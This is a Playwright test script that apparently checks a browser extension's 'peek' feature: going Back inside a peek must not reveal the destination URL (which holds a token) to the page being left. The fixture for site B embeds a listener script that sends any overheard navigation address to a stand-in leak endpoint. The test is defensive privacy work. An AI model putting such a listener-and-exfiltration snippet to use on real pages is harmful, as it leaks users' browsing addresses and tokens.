// Chromium: Back inside a peek of another site goes through the peek page,
// so the page being left never hears where Back goes (no navigate event, no
// extension event with the address). Build first (`pnpm build`).
import { check, launch } from './launch.mjs';

const ctx = await launch(process.argv[2]);
try {
  const leaks = [];
  await ctx.route('https://example.com/', (r) => r.fulfill({ contentType: 'text/html',
    body: '<a id="l" href="https://a.test/private?token=1" style="position:fixed;top:20px;left:30px">peek</a>' }));
  await ctx.route('https://a.test/**', (r) => r.fulfill({ contentType: 'text/html', body: '<title>A</title><h1 id="a">A</h1>' }));
  // B reports any address it hears it is leaving for.
  await ctx.route('https://b.test/', (r) => r.fulfill({ contentType: 'text/html', body: `<title>B</title><h1>B</h1><script>
    const leak = (url) => fetch('https://b.test/leak?' + encodeURIComponent(url), { keepalive: true });
    navigation.addEventListener('navigate', (event) => { if (!event.destination.url.startsWith('https://b.test/')) leak(event.destination.url); });
    for (const type of ['arc-peek:replace', 'arc-peek:push', 'arc-peek:traverse']) {
      addEventListener(type, (event) => { if (typeof event.detail === 'string') leak(event.detail); }, true);
    }
  </script>` }));
  await ctx.route('https://b.test/leak?*', (r) => {
    leaks.push(decodeURIComponent(new URL(r.request().url()).search.slice(1)));
    return r.fulfill({ status: 204 });
  });
  const page = await ctx.newPage();
  await page.goto('https://example.com/');
  await page.click('#l', { modifiers: ['Shift'] });
  await page.waitForTimeout(1800);
  const frame = (host) => page.frames().find((f) => f.url().startsWith(`https://${host}/`));
  check('the peek shows A', !!frame('a.test'));
  await frame('a.test').evaluate(() => { location.href = 'https://b.test/'; });
  await page.waitForTimeout(1500);
  check('then B', !!frame('b.test') && !frame('a.test'));
  await frame('b.test').evaluate(() => history.back());
  await page.waitForTimeout(1500);
  check('B’s history.back() brings A back', !!frame('a.test') && !frame('b.test'), page.frames().map((f) => f.url()).join(' '));
  check('B never heard where Back went', leaks.length === 0, JSON.stringify(leaks));
  check('the host page stayed', page.url() === 'https://example.com/', page.url());
} finally {
  await ctx.close();
}
